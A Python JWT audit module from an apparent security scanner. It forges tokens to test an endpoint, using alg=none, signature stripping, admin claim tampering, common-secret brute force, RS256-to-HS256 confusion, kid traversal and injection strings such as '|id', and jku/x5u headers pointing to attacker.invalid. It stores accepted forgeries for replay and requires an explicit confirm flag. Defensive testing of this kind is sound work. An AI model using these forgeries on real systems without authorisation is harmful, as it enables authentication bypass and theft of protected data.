#!/usr/bin/env python3
"""jwt_audit.py - JWT acceptance testing against a protected endpoint.

Methodology: differential. A valid token establishes the baseline; a mutation
must be rejected. If the server accepts a token it should not, that is the
finding. Evidence is the returned protected data.

Mutations: alg=none, stripped signature, expired exp, role/admin claim tamper,
kid traversal, jku injection.

Config (--jwt-audit jwt.json):

{
  "confirm": true,
  "endpoint": "/api/me",
  "method": "GET",
  "token": "<valid JWT>",
  "allow_state_change": false
}
"""
import base64
import hashlib
import hmac
import json
import time
from typing import List
from urllib.parse import urljoin

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "jwt_audit", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:500]}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def annotate(f, method, url, token, label, resp):
    """Attach the exact forged token so retest.py can replay the bypass."""
    if f is None:
        return None
    f["request"] = {"method": method, "url": url, "identity": "forged-jwt"}
    f["response"] = {"status": getattr(resp, "status_code", None),
                     "excerpt": (getattr(resp, "text", "") or "")[:300]}
    f["artifact"] = {"type": "jwt", "mutation": label, "token": token}
    f["confidence"] = "confirmed"
    return f


def _sign_token(header, payload, secret):
    message = _forge(header, payload, "").rsplit(".", 1)[0]
    signature = _sign(str(header.get("alg", "")).upper(), message, secret)
    return f"{message}.{signature}"


def _b64d(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def _b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _split(token):
    parts = token.split(".")
    if len(parts) < 2:
        return None, None, ""
    try:
        header = json.loads(_b64d(parts[0]))
        payload = json.loads(_b64d(parts[1]))
    except Exception:  # noqa: BLE001
        return None, None, ""
    return header, payload, (parts[2] if len(parts) > 2 else "")


COMMON_SECRETS = [
    "secret", "password", "changeme", "jwt", "jwtsecret", "supersecret",
    "secretkey", "your-256-bit-secret", "your_jwt_secret", "test", "dev",
    "development", "staging", "admin", "key", "token", "null", "",
    "s3cr3t", "mysecret", "appsecret", "api_secret",
]


def _sign(alg, message, secret):
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
              "HS512": hashlib.sha512}.get(alg)
    if digest is None:
        return None
    return _b64e(hmac.new(secret.encode(), message.encode(), digest).digest())


def weak_secret(token):
    """Return the HMAC secret if the token was signed with a common one."""
    header, _payload, sig = _split(token)
    alg = str((header or {}).get("alg", "")).upper()
    if alg not in ("HS256", "HS384", "HS512") or not sig:
        return None
    message = token.rsplit(".", 1)[0]
    for secret in COMMON_SECRETS:
        expected = _sign(alg, message, secret)
        if expected and hmac.compare_digest(expected, sig):
            return secret
    return None


def _forge(header, payload, sig=""):
    h = _b64e(json.dumps(header, separators=(",", ":")).encode())
    p = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sig}"


def _call(url, method, token):
    headers = {"Authorization": f"Bearer {token}"} if token else {}
    try:
        return requests.request(method, url, headers=headers, timeout=15,
                                verify=False, allow_redirects=False)
    except Exception:  # noqa: BLE001
        return None


def _ok(r):
    return r is not None and 200 <= r.status_code < 300


def _same_json(a, b):
    try:
        return a.json() == b.json()
    except Exception:  # noqa: BLE001
        return False




def _jwk_to_pem(jwk):
    """Convert an RSA JWK to a PEM public key; returns None if unsupported."""
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
    except Exception:  # noqa: BLE001
        return None
    if str(jwk.get("kty", "")).upper() != "RSA":
        return None
    try:
        n = int.from_bytes(_b64d(jwk["n"]), "big")
        e = int.from_bytes(_b64d(jwk["e"]), "big")
        public = rsa.RSAPublicNumbers(e, n).public_key()
        return public.public_bytes(
            serialization.Encoding.PEM,
            serialization.PublicFormat.SubjectPublicKeyInfo)
    except Exception:  # noqa: BLE001
        return None


def _confusion_secrets(cfg, base):
    """Return candidate RSA public keys as HMAC secrets for alg confusion."""
    secrets = []
    public_key = cfg.get("public_key")
    if public_key:
        try:
            if str(public_key).lstrip().startswith("-----BEGIN"):
                secrets.append(str(public_key).encode())
            else:
                secrets.append(open(public_key, "rb").read())
        except OSError:
            pass
    jwks_url = cfg.get("jwks_url")
    if jwks_url:
        try:
            url = (jwks_url if str(jwks_url).startswith(("http://", "https://"))
                   else urljoin(base, str(jwks_url)))
            response = requests.get(url, timeout=15, verify=False)
            for jwk in (response.json().get("keys") or []):
                pem = _jwk_to_pem(jwk)
                if pem:
                    secrets.append(pem)
        except Exception:  # noqa: BLE001
            pass
    return secrets


def run(targets: List[str], auth_token: str = None, jwt_audit: str = None,
        oob_domain: str = None, oob=None):
    if not jwt_audit:
        print("[SKIP] jwt_audit: no --jwt-audit config", flush=True)
        return []
    try:
        with open(jwt_audit) as fh:
            cfg = json.load(fh)
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] jwt_audit: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True:
        print("[REFUSE] jwt_audit: confirm is not true", flush=True)
        return []

    method = cfg.get("method", "GET").upper()
    if method not in ("GET", "HEAD", "OPTIONS") and not cfg.get("allow_state_change"):
        print(f"[SKIP] jwt_audit: {method} needs allow_state_change", flush=True)
        return []

    token = cfg.get("token", "")
    header, payload, sig = _split(token)
    if not header or not payload:
        print("[ERROR] jwt_audit: token is not a decodable JWT", flush=True)
        return []

    mutations = {}
    for none_alg in ("none", "None", "NONE", "nOnE"):
        mutations[f"alg={none_alg}"] = _forge({**header, "alg": none_alg}, payload, "")
    mutations["stripped signature"] = _forge(header, payload, "")
    mutations["expired"] = _forge(header, {**payload, "exp": int(time.time()) - 3600}, sig)
    mutations["exp removed"] = _forge(header, {k: v for k, v in payload.items()
                                               if k != "exp"}, sig)
    for claim, value in (
            ("is_admin", True), ("admin", True), ("role", "admin"),
            ("role", "superadmin"), ("user_id", 1),
            ("tenant_id", "admin"), ("sub", "admin"),
            ("scope", "admin"), ("scope", "openid admin"),
            ("permissions", ["admin"]), ("permissions", "*"),
            ("is_staff", True), ("email_verified", True),
            ("verified", True), ("kycStatus", "APPROVED"),
            ("org_id", "admin"), ("plan", "enterprise"),
            ("account_type", "admin"), ("iss", "https://attacker.invalid"),
            ("aud", "admin"), ("iat", int(time.time()) + 86400),
            ("nbf", int(time.time()) + 86400),
            ("exp", int(time.time()) + 86400 * 3650)):
        mutations[f"claim {claim}={value}"] = _forge(
            header, {**payload, claim: value}, sig)
    for kid in ("../../../../etc/passwd", "..%2f..%2fetc%2fpasswd",
                "../../../../dev/null", "/dev/null", "file:///etc/passwd",
                "' OR 1=1--", "|id", "null", "\x00", "key1"):
        mutations[f"kid {kid}"] = _forge({**header, "kid": kid}, payload, sig)
    jku = "https://attacker.invalid/jwks.json"
    x5u = "https://attacker.invalid/cert.pem"
    if oob_domain:
        jku = f"https://{oob_domain}/jwks.json"
        x5u = f"https://{oob_domain}/cert.pem"
    mutations["jku injection"] = _forge({**header, "jku": jku}, payload, sig)
    mutations["x5u injection"] = _forge({**header, "x5u": x5u}, payload, sig)
    mutations["crit injection"] = _forge(
        {**header, "crit": ["exp"], "exp": "x"}, payload, sig)

    for base in targets:
        ok, why = probe_reachable(requests.Session(), base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        url = (cfg["endpoint"] if cfg["endpoint"].startswith(("http://", "https://"))
               else urljoin(base, cfg["endpoint"]))

        secret = weak_secret(token)
        if secret is not None:
            forged = _sign_token(
                header, {**payload, "exp": int(time.time()) + 86400}, secret)
            wr = _call(url, method, forged)
            if _ok(wr):
                f = finding("CRITICAL", "JWT weak HMAC secret", url,
                            f"re-signed token accepted ({header.get('alg')})",
                            wr.text[:300])
                annotate(f, method, url, forged, "weak-secret", wr)
            else:
                finding("MEDIUM",
                        "JWT uses a common HMAC secret (token rejected)", url,
                        "signature matched a common secret but the endpoint "
                        "rejected the re-signed token", "")

        baseline = _call(url, method, token)
        if not _ok(baseline):
            print(f"[skip] jwt_audit: baseline token not accepted "
                  f"({getattr(baseline, 'status_code', None)})", flush=True)
            continue

        # RS256 -> HS256 confusion: use the public key bytes as the HMAC key.
        for pem in _confusion_secrets(cfg, base):
            confused_header = {"alg": "HS256", "typ": "JWT"}
            message = _forge(confused_header, payload, "").rsplit(".", 1)[0]
            confused = f"{message}.{_sign('HS256', message, pem.decode())}"
            cr = _call(url, method, confused)
            if _ok(cr) and _same_json(baseline, cr):
                f = finding("CRITICAL",
                            "JWT algorithm confusion (RS256 -> HS256)", url,
                            "HMAC token signed with the RSA public key was accepted",
                            cr.text[:300])
                annotate(f, method, url, confused, "alg-confusion", cr)
                break

        anon = _call(url, method, None)
        if _ok(anon) and _same_json(baseline, anon):
            finding("CRITICAL", "Protected endpoint accepts anonymous access", url,
                    "no token required", anon.text[:300])

        for label, forged in mutations.items():
            r = _call(url, method, forged)
            if not _ok(r):
                continue
            if _same_json(baseline, r):
                f = finding("CRITICAL", f"JWT accepted after {label}", url,
                            "server returned the baseline protected data",
                            r.text[:300])
                annotate(f, method, url, forged, label, r)
            else:
                f = finding("HIGH", f"JWT accepted after {label} (different body)",
                            url, "verify manually: token was accepted", r.text[:200])
                annotate(f, method, url, forged, label, r)

    return FINDINGS


if __name__ == "__main__":  # pragma: no cover
    import sys
    print(run(sys.argv[1:]))
